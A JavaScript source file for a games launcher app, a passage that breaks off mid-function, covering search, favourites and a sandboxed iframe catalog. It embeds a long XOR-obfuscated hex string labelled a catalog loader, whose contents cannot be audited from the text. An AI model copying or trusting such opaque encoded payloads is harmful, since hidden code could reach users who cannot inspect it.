/**
 * ============================================================================
 *  GamesApp.js — Vault Games Station (Search Finally Fixed Edition)
 * ============================================================================
 *
 *  2AM DEV JOURNAL:
 *  Look, we don't talk about the old Games search bar. It used to scrape a
 *  tiny secondary dropdown above an unfiltered wall and straight-up shrug if
 *  the remote catalog loaded half a second late. Now:
 *   1. Search filters the ACTUAL game grid LIVE inside the sandboxed wall.
 *   2. Typing `/` anywhere (even inside the iframe!) jumps straight to search.
 *   3. Favorites + Recently Played shelf sits cleanly up top (localStorage).
 *   4. Random Game ("Surprise Me") + live Total Game Count in the header.
 *   5. Class-clown loading quips entertain you while the catalog wakes up.
 *
 *  FRAGILE-CODE WARNING (DO NOT TOUCH OR IT EXPLODES SECURITY):
 *  Keep `sandbox="allow-scripts"` WITHOUT `allow-same-origin`!
 *  The third-party catalog runs in an opaque origin on purpose so it can
 *  NEVER read VaultOS cookies, localStorage, or Firebase auth tokens.
 *  All communication crosses the border strictly via validated postMessage.
 *
 *  PLAIN-ENGLISH WORKAROUND RECAP:
 *  - Because keyboard events inside an iframe do NOT bubble up to the parent
 *    window, our sandbox bridge listens for `/` inside the iframe and fires
 *    `vault:focus-search` over postMessage so `/` works even after you click
 *    the game wall.
 *  - Remote game tiles hydrate asynchronously, so the sandbox runs a short
 *    startup poll + MutationObserver to re-apply your search query the instant
 *    cards finish appearing.
 *
 *  FUTURE-YOU TODO:
 *  - Add category/tag quick filters once we map genre metadata.
 *  - Sync Favorites to Firebase user profile when logged in.
 * ============================================================================
 */

import AppRegistry from '../core/AppRegistry.js';
import { getAppIconSvg, getUiIconSvg } from '../ui/IconRegistry.js';
import { startQuipCycle } from '../ui/LoadingQuips.js';

const mountedCleanup = new WeakMap();
const STORAGE_FAVS_KEY = 'vault_games_favorites_v1';
const STORAGE_RECENT_KEY = 'vault_games_recent_v1';
const MAX_FAVORITE_GAMES = 50;
const MAX_RECENT_GAMES = 14;

// DO NOT EDIT THIS PAYLOAD STRING — XOR-obfuscated Zen GS catalog loader.
const ZEN_GS_PAYLOAD = `3a5de05d5072837d55bd1a48708b601bc6767f40d72300e3524126a22f5de05d5072837d55bd5b1a7d8c7d49bd455274ca6106b7111f6fd72200fc0f5b28867755f2475b3d833906a71a402dd7414fe75a5d61c47449fa5e706e8b6078fa57562e9a7349e6567a689e3a53bb404664996649bd5a1f34c33e0aa31a1a3d98774fe0415d26996f17c50e6824dc2608a4050235d3245ea6050431dc200ca6050035df250fa30b0535d8770da60550308c250ea3070530dd200df3055631de205ea3560533dd2619b9110532d92308a3050730d82458a2010032dc700ca4040730de240ea2030163dc210df6055531df240fa3050434dc740df00407348f245ea3060432c83e19a3070034dc760dad000b308b245da2000432dc7008ad000231d9205ea3000565dc740ca0050730dc2509a3550563dd2609f0055630df250fb76e1d6b8b6213dd1a1f45d74919a30b0432dd260ca50400358b205da7550535dc260df00156308b2508a3070533dc710dac040531d8205ea3560533dd2609f3050430d2205da2000435dc250df00506318b205da3060532dc250da0015730d9240da3040736dc760da4050a308f205da3070163dd260cad040724c6300dad040731de250ba2000067d87409f3050030de245ea7560435dd260da4040730d32408a3020565dc710cac015630d3245da7550531dc2a09f3040031d9240ca3560533dd7309f3050630de240ca3060162dc210da30504348c245fa302053fdc7709f30507348f250fa20b0432c84f15f852432ea23b17d6780e5dd32217a70b1f37d82417a0021f37dc2b17a30b1f37da2517a40b1f34da2a66b9770e4b8b6653bb555f69856013d1524763c47c54e21b1a29d2240ff0061a2aa24006d852476ec47457fa5c412eae734ff01d5d699d3a12ba000563df3b17c5630e2e8c6755f6475a69843a5fbc484567983243a8010230dc2308a3010537c66317e6400e2490754bb718573d8c7d49bd420e36d16307e6401d6a8f7c5ce15b0877c13912ee4b6d3b996115f65b5274a97d5ff072472e9b3b00ed0e1b7ec13a43a90f022fc13a43a90f072fc13a43a90f042fc13a43a90f0b2fc13a43a90f0132c33b05ab0d033d97605ee1464168ca3041b7181b7ed42c05a51a1d7285414fe75a5d61c2210dbc084e2fc25612b97f0e24c53010c5631824c57e15ff40112aa73e52a8031f68d72217fe0e032a9e3e58b9545c3bda2952f31b6043a65412ee455274ca7f4fa8575c659f7f5efb471d6598775ae156766a8f7f5efb471b248e7b4db71a086b9e3c52f10e1161c83976f4475b28987355f15c5e2ec33c4ffa604774837c5cbd00052fc46157fc50562ed83e03bc085a60c2411db3601d768b605efb477d698e7712c61d4367987755e17d5c628f3c52fb4056749e505ef35c4163c27f4fb9601d688f6a4fc65a516a837c5cbc08566a99771bbd575c659f7f5efb471d64857642e94f5769896756f05d47288e7d58e05e56689e5757f05e56689e3b15f4434363847678fd5a5f62c27f4fbc087e3bc83119be5e4728837600e8565f758f6976a811107c8d3000e8445a688e7d4cbb6c6c7c8d6006f3465d659e7b54fb1b1a7d812f0aae471520897e5ef441676f877754e0471b72c36f00f3465d659e7b54fb13542ec36952f31b472f897e5ef441676f877754e0471b72c32952f31b587a967c10be0d0e56c47e5efb54476ec02112e7564773987c00fc551b6fd42f6bbb5f56688d6653bc5a0e36d1645ae713513bc87a4fe143403cc53d19be63686fc13966ae501520893c4bf44156689e5c54f1561520893c4bf44156689e5c54f1561d748f7f54e356706e837e5fbd501a3d9c7349b5400e6285714ef8565d72c47149f0524763af7e5ef8565d72c23048f6415a769e3012ae401d75987106f7187f3d993c5ae64a5d65d72300e61d40639e534fe1415a649f665ebd1157679e7316f7111f64c32948bb405672ab664fe75a51739e7713b75752728b3f56b71f7e2fd16115e65647479e6649fc5146728f3a19f1524767c7624bb71f6356c3294fe74a486f8c3a68b31560288b664fe75a51739e7748bc555c74c2645ae7136c67d72200ca520f55c4734fe1415a649f665ee61d5f6384754ffd086c67c13912ee455274ca4d55a8601d679e6649fc5146728f6160ca526e28847356f0085a60c24d55bb405f6f897713a51f062fd72f06b75752728b3f19b3156c68cb2f06b75752728b3f59b7151559843306a81157679e7316f8111520b57c1aa80e11628b665ab8434324c36115e65647479e6649fc5146728f3a64fb1f60288b664fe75a51739e7748ce6c525bc4645af946562fd16f46f6524765823a64bc484e75c47d55f0414169982f5de05d5072837d55bd1a4861c23b46ae500e75d17654f6465e63846615fd565262c4734be5565d62a97a52f9571b75c3294fa8405672be7b56f05c4672c2744efb50476f857c13bc48587a967513bc4e1f308f2112e8554668896652fa5d1342a93a53bc484774936953a81b1124c17a12bb415676867358f01b1c5db42216ac521e60b73d5cfc1f1124c3295dfa411b708b601be60e1124c66306a51f513d9b2e53bb5f56688d6653ae42183bd83b40f70e436798615edc5d472e823c48e0514072983a4ab9011a2adb2412cb70785dc26314a71a1645a13c57f05d5472824f00e6180e559e6052fb541d60987d56d65b5274a97d5ff01b512fd16f49f0474674843248bb40436a836613b71f112fc47452f9475674c25054fa5f5667843b00e8505272897a13ca1a48748f664ee75d13689f7e57ae4e4e609f7c58e15a5c68ca5e78bd50512f91645ae713593bda2913f3465d659e7b54fb135d7ec23b40fc551b6cd42f78bb5f56688d6653e94f1271837c5ffa441d608f6658fd1a4865883a55e05f5f2fd1605ee1464168d16f5df047506ec25160ff18185bc13004e30e112da24017ee505265827701b75d5c2b996654e756117bc33c4ffd565d2e8c6755f6475a69843a49bc4841639e6749fb134128857904e71d4763926613bc096374857f52e6561d748f785ef6471b2fd16f12bb475b63843a5de05d5072837d55bd4b1a7d9c7349b5560e42a93a43bc085620cc7715f9565d619e7a04f6511b63c32855ed1b1a3d973b60b7505272897a19c81b5d7ec32946bc1b1a3d97744efb50476f857c1bd27c1b43c36952f31b5469c3605ee1464168d17554a80208708b601bf80e685bd1744efb50476f857c1bd41b522f917b5dbd521a60856013e3524126902f0bae490f67c47e5efb54476ed16810be1a5a60c27f15fc5d5763925d5dbd52687cb73b07a51a5e289a6748fd1b525d904f12ae4e722eaf3b00e1414a7dab3a71c67c7d289a7349e6561b6a85715af960476998735cf01d54639e5b4ff05e1b24b5685ce5111a7a963060c8111a2f97715ae1505b2eb53b40e8721b56c3296ba85e0861c23b00e8405672be7b56f05c4672c2744efb50476f857c13bc487449c27c4ef95f1a7bc6230ea5031a3d9e6042ee7f702e8c6755f6475a69843a7ebc487449c25712e81a4e658b6658fd1b6c2f915574bd5d466a863b46e81a1b2fd1`;

function isSafeHttpUrl(rawUrl) {
  if (typeof rawUrl !== 'string' || !rawUrl.trim()) return false;
  try {
    const parsed = new URL(rawUrl.trim());
    return parsed.protocol === 'http:' || parsed.protocol === 'https:';
  } catch {
    return false;
  }
}

function readStoredList(key) {
  try {
    const parsed = JSON.parse(localStorage.getItem(key) || '[]');
    if (!Array.isArray(parsed)) return [];
    return parsed.filter(
      item => item && typeof item.title === 'string' && item.title.trim()
    );
  } catch {
    return [];
  }
}

function writeStoredList(key, items) {
  try {
    localStorage.setItem(key, JSON.stringify(items));
  } catch {}
}

// Crisp inline SVG helpers for Games UI (zero raw emojis!)
const SVG_SHUFFLE = `<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><polyline points="16 3 21 3 21 8"/><line x1="4" y1="20" x2="21" y2="3"/><polyline points="21 16 21 21 16 21"/><line x1="15" y1="15" x2="21" y2="21"/><line x1="4" y1="4" x2="9" y2="9"/></svg>`;
const SVG_STAR = (filled) => `<svg width="13" height="13" viewBox="0 0 24 24" fill="${filled ? 'currentColor' : 'none'}" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/></svg>`;
const SVG_CLOCK = `<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><circle cx="12" cy="12" r="10"/><polyline points="12 6 12 12 16 14"/></svg>`;

function injectHostStyles() {
  if (document.getElementById('vault-games-host-styles')) return;
  const s = document.createElement('style');
  s.id = 'vault-games-host-styles';
  s.textContent = `
    .vg-root {
      display: flex;
      flex-direction: column;
      height: 100%;
      background: #0a0a10;
      color: #f4f4f7;
      font-family: var(--vault-font-sans, -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif);
      position: relative;
      overflow: hidden;
    }

    /* Header bar */
    .vg-header {
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 12px;
      padding: 10px 16px;
      background: rgba(16, 16, 24, 0.94);
      border-bottom: 1px solid rgba(255, 255, 255, 0.08);
      flex-shrink: 0;
      flex-wrap: wrap;
    }
    .vg-brand {
      display: flex;
      align-items: center;
      gap: 10px;
      min-width: 0;
    }
    .vg-brand-icon {
      display: inline-flex;
      align-items: center;
      justify-content: center;
      width: 30px;
      height: 30px;
      border-radius: 8px;
      background: rgba(139, 92, 246, 0.14);
      border: 1px solid rgba(139, 92, 246, 0.28);
      color: #c4b5fd;
    }
    .vg-title-group {
      display: flex;
      align-items: baseline;
      gap: 8px;
    }
    .vg-title {
      font-size: 14.5px;
      font-weight: 700;
      letter-spacing: -0.015em;
      color: #f4f4f7;
    }
    .vg-count {
      font-family: var(--vault-font-mono, monospace);
      font-size: 11px;
      color: #8f8fa3;
      padding: 2px 7px;
      border-radius: 6px;
      background: rgba(255, 255, 255, 0.04);
      border: 1px solid rgba(255, 255, 255, 0.07);
      white-space: nowrap;
    }
    .vg-count.filtering {
      color: #c4b5fd;
      background: rgba(139, 92, 246, 0.14);
      border-color: rgba(139, 92, 246, 0.32);
    }

    /* Controls (Search + Random) */
    .vg-controls {
      display: flex;
      align-items: center;
      gap: 8px;
      flex: 1;
      justify-content: flex-end;
      min-width: 240px;
    }
    .vg-search-wrap {
      position: relative;
      flex: 1;
      max-width: 320px;
      min-width: 170px;
    }
    .vg-search-ico {
      position: absolute;
      left: 11px;
      top: 50%;
      transform: translateY(-50%);
      display: inline-flex;
      color: #78788a;
      pointer-events: none;
    }
    .vg-search-input {
      width: 100%;
      height: 34px;
      padding: 0 54px 0 33px;
      border-radius: 9px;
      border: 1px solid rgba(255, 255, 255, 0.10);
      background: rgba(7, 7, 12, 0.85);
      color: #f4f4f7;
      font-size: 12.5px;
      outline: none;
      box-sizing: border-box;
      transition: border-color 150ms cubic-bezier(0.16, 1, 0.3, 1),
                  box-shadow 150ms cubic-bezier(0.16, 1, 0.3, 1),
                  background 150ms cubic-bezier(0.16, 1, 0.3, 1);
    }
    .vg-search-input::placeholder {
      color: #6c6c80;
    }
    .vg-search-input:focus {
      border-color: rgba(139, 92, 246, 0.65);
      box-shadow: 0 0 0 3px rgba(139, 92, 246, 0.16);
      background: rgba(10, 10, 16, 0.96);
    }
    .vg-search-kbd {
      position: absolute;
      right: 9px;
      top: 50%;
      transform: translateY(-50%);
      font-family: var(--vault-font-mono, monospace);
      font-size: 10.5px;
      padding: 1px 6px;
      border-radius: 5px;
      border: 1px solid rgba(255, 255, 255, 0.10);
      background: rgba(255, 255, 255, 0.04);
      color: #78788a;
      pointer-events: none;
    }
    .vg-search-clear {
      position: absolute;
      right: 8px;
      top: 50%;
      transform: translateY(-50%);
      display: none;
      align-items: center;
      justify-content: center;
      width: 20px;
      height: 20px;
      border-radius: 5px;
      border: none;
      background: rgba(255, 255, 255, 0.08);
      color: #c8c8d8;
      cursor: pointer;
      font-size: 14px;
      line-height: 1;
      padding: 0;
      transition: background 150ms cubic-bezier(0.16, 1, 0.3, 1), color 150ms;
    }
    .vg-search-clear:hover {
      background: rgba(255, 255, 255, 0.16);
      color: #ffffff;
    }

    .vg-random-btn {
      display: inline-flex;
      align-items: center;
      gap: 6px;
      height: 34px;
      padding: 0 12px;
      border-radius: 9px;
      border: 1px solid rgba(139, 92, 246, 0.38);
      background: rgba(139, 92, 246, 0.16);
      color: #e9e4ff;
      font-size: 12px;
      font-weight: 600;
      cursor: pointer;
      white-space: nowrap;
      transition: background 150ms cubic-bezier(0.16, 1, 0.3, 1),
                  border-color 150ms cubic-bezier(0.16, 1, 0.3, 1),
                  transform 150ms cubic-bezier(0.16, 1, 0.3, 1);
    }
    .vg-random-btn:hover {
      background: rgba(139, 92, 246, 0.28);
      border-color: rgba(167, 139, 250, 0.65);
      color: #ffffff;
    }
    .vg-random-btn:active {
      transform: scale(0.97);
    }
    .vg-random-btn:disabled {
      opacity: 0.45;
      cursor: not-allowed;
    }

    /* Favorites & Recently Played Shelf */
    .vg-shelf {
      display: flex;
      flex-direction: column;
      gap: 8px;
      padding: 10px 16px;
      background: rgba(13, 13, 20, 0.92);
      border-bottom: 1px solid rgba(255, 255, 255, 0.07);
      flex-shrink: 0;
    }
    .vg-shelf-top {
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 10px;
    }
    .vg-shelf-tabs {
      display: inline-flex;
      gap: 4px;
      background: rgba(255, 255, 255, 0.04);
      padding: 2px;
      border-radius: 8px;
      border: 1px solid rgba(255, 255, 255, 0.07);
    }
    .vg-shelf-tab {
      display: inline-flex;
      align-items: center;
      gap: 5px;
      padding: 4px 10px;
      border-radius: 6px;
      border: none;
      background: transparent;
      color: #8f8fa3;
      font-size: 11.5px;
      font-weight: 600;
      cursor: pointer;
      transition: background 150ms cubic-bezier(0.16, 1, 0.3, 1), color 150ms;
    }
    .vg-shelf-tab.active {
      background: rgba(139, 92, 246, 0.22);
      color: #f4f4f7;
    }
    .vg-shelf-note {
      font-size: 11px;
      color: #6c6c80;
    }
    .vg-shelf-strip {
      display: flex;
      gap: 8px;
      overflow-x: auto;
      padding-bottom: 2px;
      scrollbar-width: thin;
    }
    .vg-shelf-card {
      display: inline-flex;
      align-items: center;
      gap: 8px;
      padding: 5px 8px 5px 6px;
      border-radius: 9px;
      background: rgba(255, 255, 255, 0.035);
      border: 1px solid rgba(255, 255, 255, 0.08);
      color: #f4f4f7;
      cursor: pointer;
      flex-shrink: 0;
      max-width: 210px;
      transition: background 150ms cubic-bezier(0.16, 1, 0.3, 1),
                  border-color 150ms cubic-bezier(0.16, 1, 0.3, 1),
                  transform 150ms cubic-bezier(0.16, 1, 0.3, 1);
    }
    .vg-shelf-card:hover {
      background: rgba(255, 255, 255, 0.07);
      border-color: rgba(139, 92, 246, 0.45);
      transform: translateY(-1px);
    }
    .vg-shelf-thumb {
      width: 26px;
      height: 26px;
      border-radius: 6px;
      object-fit: cover;
      background: #181824;
      flex-shrink: 0;
    }
    .vg-shelf-thumb-fallback {
      width: 26px;
      height: 26px;
      border-radius: 6px;
      background: rgba(139, 92, 246, 0.16);
      color: #c4b5fd;
      display: inline-flex;
      align-items: center;
      justify-content: center;
      flex-shrink: 0;
    }
    .vg-shelf-name {
      font-size: 12px;
      font-weight: 500;
      overflow: hidden;
      text-overflow: ellipsis;
      white-space: nowrap;
    }
    .vg-shelf-star {
      display: inline-flex;
      align-items: center;
      justify-content: center;
      width: 22px;
      height: 22px;
      border-radius: 6px;
      border: none;
      background: transparent;
      color: #6c6c80;
      cursor: pointer;
      padding: 0;
      flex-shrink: 0;
      transition: color 150ms, background 150ms;
    }
    .vg-shelf-star:hover {
      background: rgba(255, 255, 255, 0.08);
      color: #fbbf24;
    }
    .vg-shelf-star.starred {
      color: #fbbf24;
    }
    .vg-shelf-empty {
      font-size: 11.5px;
      color: #78788a;
      padding: 4px 2px;
    }

    /* Frame host + Class-Clown Loading Overlay */
    .vg-frame-host {
      flex: 1;
      min-height: 0;
      position: relative;
      display: flex;
      background: #0a0a10;
    }
    .vg-loader {
      position: absolute;
      inset: 0;
      z-index: 5;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      gap: 14px;
      padding: 24px;
      text-align: center;
      background: rgba(10, 10, 16, 0.94);
      backdrop-filter: blur(10px);
      transition: opacity 150ms cubic-bezier(0.16, 1, 0.3, 1);
    }
    .vg-loader.hidden {
      opacity: 0;
      pointer-events: none;
    }
    .vg-spinner {
      width: 34px;
      height: 34px;
      border-radius: 50%;
      border: 2.5px solid rgba(255, 255, 255, 0.08);
      border-top-color: #8b5cf6;
      animation: vg-spin 0.75s linear infinite;
    }
    @keyframes vg-spin {
      to { transform: rotate(360deg); }
    }
    .vg-loader-title {
      font-size: 14px;
      font-weight: 600;
      color: #f4f4f7;
    }
    .vg-loader-quip {
      font-size: 12.5px;
      color: #a78bfa;
      max-width: 380px;
      min-height: 20px;
    }
  `;
  document.head.appendChild(s);
}

function buildSandboxDocument() {
  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<style>
  * { box-sizing: border-box; }
  html, body {
    margin: 0;
    padding: 0;
    min-height: 100%;
    background: #0a0a10;
    color: #f4f4f7;
    font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif;
    scrollbar-width: thin;
    scrollbar-color: rgba(255, 255, 255, 0.14) transparent;
  }
  .zg-grid {
    display: grid;
    grid-template-columns: repeat(auto-fill, minmax(152px, 1fr));
    gap: 14px;
    padding: 18px;
  }
  .zg-card {
    background: rgba(20, 20, 29, 0.88);
    border: 1px solid rgba(255, 255, 255, 0.08);
    border-radius: 12px;
    overflow: hidden;
    cursor: pointer;
    transition: transform 150ms cubic-bezier(0.16, 1, 0.3, 1),
                border-color 150ms cubic-bezier(0.16, 1, 0.3, 1),
                box-shadow 150ms cubic-bezier(0.16, 1, 0.3, 1);
    display: flex;
    flex-direction: column;
  }
  .zg-card:hover {
    transform: translateY(-3px);
    border-color: rgba(139, 92, 246, 0.55);
    box-shadow: 0 12px 28px rgba(0, 0, 0, 0.55), 0 0 0 1px rgba(139, 92, 246, 0.25);
  }
  .zg-cover {
    width: 100%;
    aspect-ratio: 1;
    object-fit: cover;
    background: #11111a;
    display: block;
  }
  .zg-title {
    padding: 9px 11px;
    font-size: 12.5px;
    font-weight: 600;
    color: #f4f4f7;
    text-align: center;
    white-space: nowrap;
    overflow: hidden;
    text-overflow: ellipsis;
  }
  /* Star button pinned cleanly to the top-right corner of every game card */
  .vault-card-star {
    position: absolute;
    top: 8px;
    right: 8px;
    z-index: 4;
    width: 28px;
    height: 28px;
    border-radius: 8px;
    border: 1px solid rgba(255, 255, 255, 0.14);
    background: rgba(10, 10, 16, 0.78);
    backdrop-filter: blur(8px);
    -webkit-backdrop-filter: blur(8px);
    color: #b5b5c4;
    display: inline-flex;
    align-items: center;
    justify-content: center;
    padding: 0;
    cursor: pointer;
    opacity: 0;
    transform: scale(0.92);
    transition: opacity 150ms cubic-bezier(0.16, 1, 0.3, 1),
                transform 150ms cubic-bezier(0.16, 1, 0.3, 1),
                color 150ms, border-color 150ms, background 150ms;
  }
  .vault-tile-host:hover .vault-card-star,
  .vault-card-star:focus-visible,
  .vault-card-star.starred {
    opacity: 1;
    transform: scale(1);
  }
  .vault-card-star:hover {
    color: #fbbf24;
    border-color: rgba(251, 191, 36, 0.55);
    background: rgba(16, 16, 24, 0.94);
  }
  .vault-card-star.starred {
    color: #fbbf24;
    border-color: rgba(251, 191, 36, 0.45);
    background: rgba(20, 16, 10, 0.86);
  }
  /* Live in-grid search filter hide class */
  .vault-tile-hidden {
    display: none !important;
  }
  #zg-empty-state {
    display: none;
    flex-direction: column;
    align-items: center;
    justify-content: center;
    gap: 8px;
    padding: 64px 20px;
    text-align: center;
    color: #8f8fa3;
  }
  #zg-empty-state.visible {
    display: flex;
  }
  #zg-empty-title {
    font-size: 15px;
    font-weight: 600;
    color: #f4f4f7;
  }
  #zg-empty-sub {
    font-size: 12.5px;
    color: #78788a;
  }
  #zg-empty-clear {
    margin-top: 6px;
    padding: 7px 14px;
    border-radius: 8px;
    border: 1px solid rgba(139, 92, 246, 0.45);
    background: rgba(139, 92, 246, 0.16);
    color: #e9e4ff;
    font-size: 12px;
    font-weight: 600;
    cursor: pointer;
  }
  #zg-empty-clear:hover {
    background: rgba(139, 92, 246, 0.28);
  }
</style>
</head>
<body>
  <div id="zg"></div>
  <div id="zg-empty-state" role="status" aria-live="polite">
    <div id="zg-empty-title">No games matched your search</div>
    <div id="zg-empty-sub">Either it does not exist yet or you misspelled it at 2am.</div>
    <button id="zg-empty-clear" type="button">Clear Search</button>
  </div>
  <script>
    (function() {
      const wall = document.getElementById('zg');
      const emptyState = document.getElementById('zg-empty-state');
      const emptyTitle = document.getElementById('zg-empty-title');
      const emptyClearBtn = document.getElementById('zg-empty-clear');

      let activeQuery = '';
      let filterTimer = 0;
      let indexedTiles = [];
      let favoriteTitles = new Set();
      let lastClickedMeta = { title: '', image: '' };

      const STAR_SVG_EMPTY = '<svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/></svg>';
      const STAR_SVG_FILLED = '<svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polygon points="12 2 15.09 8.26 22 9.27 17 14.14 18.18 21.02 12 17.77 5.82 21.02 7 14.14 2 9.27 8.91 8.26 12 2"/></svg>';

      function syncCardStarVisual(btn, titleLower) {
        if (!btn) return;
        const isFav = favoriteTitles.has(titleLower);
        btn.classList.toggle('starred', isFav);
        btn.innerHTML = isFav ? STAR_SVG_FILLED : STAR_SVG_EMPTY;
        btn.title = isFav ? 'Remove from Favorites' : 'Add to Favorites';
        btn.setAttribute('aria-label', btn.title);
      }

      function ensureCardStarButton(tile, title, titleLower, image) {
        tile.classList.add('vault-tile-host');
        if (window.getComputedStyle(tile).position === 'static') {
          tile.style.position = 'relative';
        }
        let btn = tile.querySelector(':scope > .vault-card-star');
        if (!btn) {
          btn = document.createElement('button');
          btn.type = 'button';
          btn.className = 'vault-card-star';
          btn.addEventListener('click', function(ev) {
            ev.preventDefault();
            ev.stopPropagation();
            window.parent.postMessage({
              type: 'vault:toggle-favorite',
              title: title.slice(0, 120),
              image: image || ''
            }, '*');
          });
          tile.appendChild(btn);
        }
        syncCardStarVisual(btn, titleLower);
      }

      function extractTitle(tile, img) {
        const titleNode = tile.querySelector('.zg-title, h1, h2, h3, h4, figcaption, [class*="title"], [class*="name"]');
        const raw =
          (titleNode && (titleNode.innerText || titleNode.textContent)) ||
          tile.getAttribute('data-title') ||
          tile.getAttribute('aria-label') ||
          tile.getAttribute('title') ||
          (img && (img.alt || img.getAttribute('title'))) ||
          tile.innerText ||
          tile.textContent ||
          '';
        return raw.trim().replace(/\\s+/g, ' ');
      }

      function discoverTiles() {
        const root = wall && wall.children.length ? wall : document.body;
        const found = [];
        const seen = new Set();

        function registerTile(tile, img) {
          if (!tile || tile === wall || tile === document.body || tile.id === 'zg-empty-state') return;
          if (seen.has(tile)) return;
          const title = extractTitle(tile, img);
          if (!title || title.length > 160) return;
          seen.add(tile);
          const lower = title.toLocaleLowerCase();
          const image = img ? (img.currentSrc || img.src || '') : '';
          ensureCardStarButton(tile, title, lower, image);
          found.push({ el: tile, title: title, lower: lower, image: image });
        }

        // Strategy 1: explicit .zg-card or [data-game] elements
        root.querySelectorAll('.zg-card, [data-game], [data-game-id]').forEach(function(card) {
          registerTile(card, card.querySelector('img'));
        });

        // Strategy 2: any clickable card or ancestor containing an image
        if (found.length === 0) {
          root.querySelectorAll('img').forEach(function(img) {
            if (img.closest('#zg-empty-state')) return;
            let tile = img.closest('.zg-card, a, button, [role="button"], li, article');
            if (!tile) {
              let node = img.parentElement;
              for (let depth = 0; node && node !== root && depth < 6; depth++, node = node.parentElement) {
                const txt = (node.innerText || node.textContent || '').trim();
                if (txt && txt.length <= 160 && node.querySelector('img')) {
                  tile = node;
                  break;
                }
              }
            }
            registerTile(tile || img.parentElement, img);
          });
        }

        indexedTiles = found;
        return found;
      }

      function applyLiveFilter() {
        const tiles = discoverTiles();
        const q = activeQuery.trim().toLocaleLowerCase();
        const tokens = q ? q.split(/\\s+/).filter(Boolean) : [];
        let matched = 0;

        for (let i = 0; i < tiles.length; i++) {
          const item = tiles[i];
          const isMatch = !tokens.length || tokens.every(function(tok) {
            return item.lower.indexOf(tok) !== -1;
          });
          if (isMatch) {
            item.el.classList.remove('vault-tile-hidden');
            matched++;
          } else {
            item.el.classList.add('vault-tile-hidden');
          }
        }

        const showEmpty = Boolean(q && tiles.length > 0 && matched === 0);
        if (emptyState) {
          emptyState.classList.toggle('visible', showEmpty);
          if (showEmpty && emptyTitle) {
            emptyTitle.textContent = 'No games matched "' + activeQuery.trim() + '"';
          }
        }

        window.parent.postMessage({
          type: 'vault:catalog-stats',
          total: tiles.length,
          matched: matched,
          query: activeQuery,
          ready: tiles.length > 0
        }, '*');
      }

      // Capture clicked tile cover art so Favorites & Recent shelf looks crisp
      document.addEventListener('click', function(ev) {
        const target = ev.target && ev.target.closest ? ev.target.closest('.zg-card, a, button, [role="button"]') : null;
        if (!target) return;
        const img = target.querySelector('img');
        const title = extractTitle(target, img);
        if (title) {
          lastClickedMeta = { title: title, image: img ? (img.currentSrc || img.src || '') : '' };
        }
      }, true);

      // Forward "/" shortcut from inside the iframe back to the parent search bar!
      document.addEventListener('keydown', function(ev) {
        if (ev.key === '/' && !ev.ctrlKey && !ev.metaKey && !ev.altKey) {
          const tag = (ev.target && ev.target.tagName) || '';
          if (tag === 'INPUT' || tag === 'TEXTAREA') return;
          ev.preventDefault();
          window.parent.postMessage({ type: 'vault:focus-search' }, '*');
        }
      });

      if (emptyClearBtn) {
        emptyClearBtn.addEventListener('click', function() {
          activeQuery = '';
          applyLiveFilter();
          window.parent.postMessage({ type: 'vault:clear-search' }, '*');
        });
      }

      window.addEventListener('message', function(event) {
        if (event.source !== window.parent) return;
        const data = event.data;
        if (!data || typeof data !== 'object') return;

        if (data.type === 'vault:search') {
          activeQuery = typeof data.query === 'string' ? data.query : '';
          window.clearTimeout(filterTimer);
          filterTimer = window.setTimeout(applyLiveFilter, 35);
        } else if (data.type === 'vault:random') {
          const tiles = indexedTiles.length ? indexedTiles : discoverTiles();
          const pool = activeQuery.trim()
            ? tiles.filter(function(t) { return !t.el.classList.contains('vault-tile-hidden'); })
            : tiles;
          const pickFrom = pool.length ? pool : tiles;
          if (!pickFrom.length) return;
          const chosen = pickFrom[Math.floor(Math.random() * pickFrom.length)];
          lastClickedMeta = { title: chosen.title, image: chosen.image };
          chosen.el.click();
        } else if (data.type === 'vault:sync-favorites' && Array.isArray(data.titles)) {
          favoriteTitles = new Set(
            data.titles
              .filter(function(t) { return typeof t === 'string'; })
              .map(function(t) { return t.trim().toLocaleLowerCase(); })
          );
          for (let i = 0; i < indexedTiles.length; i++) {
            const tileObj = indexedTiles[i];
            const btn = tileObj.el.querySelector(':scope > .vault-card-star');
            syncCardStarVisual(btn, tileObj.lower);
          }
        } else if (data.type === 'vault:launch-title' && typeof data.title === 'string') {
          const want = data.title.trim().toLocaleLowerCase();
          const tiles = indexedTiles.length ? indexedTiles : discoverTiles();
          const match = tiles.find(function(t) { return t.lower === want; })
            || tiles.find(function(t) { return t.lower.indexOf(want) !== -1; });
          if (match) {
            lastClickedMeta = { title: match.title, image: match.image };
            match.el.click();
          }
        }
      });

      // Re-index when third-party catalog injects cards into the DOM
      const observer = new MutationObserver(function() {
        window.clearTimeout(filterTimer);
        filterTimer = window.setTimeout(applyLiveFilter, 70);
      });
      observer.observe(wall || document.body, { childList: true, subtree: true });

      // Startup hydration poll: catches async script rendering for the first 10s
      let pollCount = 0;
      const pollId = window.setInterval(function() {
        pollCount++;
        const prevCount = indexedTiles.length;
        applyLiveFilter();
        if ((indexedTiles.length > 0 && indexedTiles.length === prevCount && pollCount > 4) || pollCount >= 40) {
          window.clearInterval(pollId);
        }
      }, 250);

      window.addEventListener('zengs:select', function(event) {
        const detail = event.detail || {};
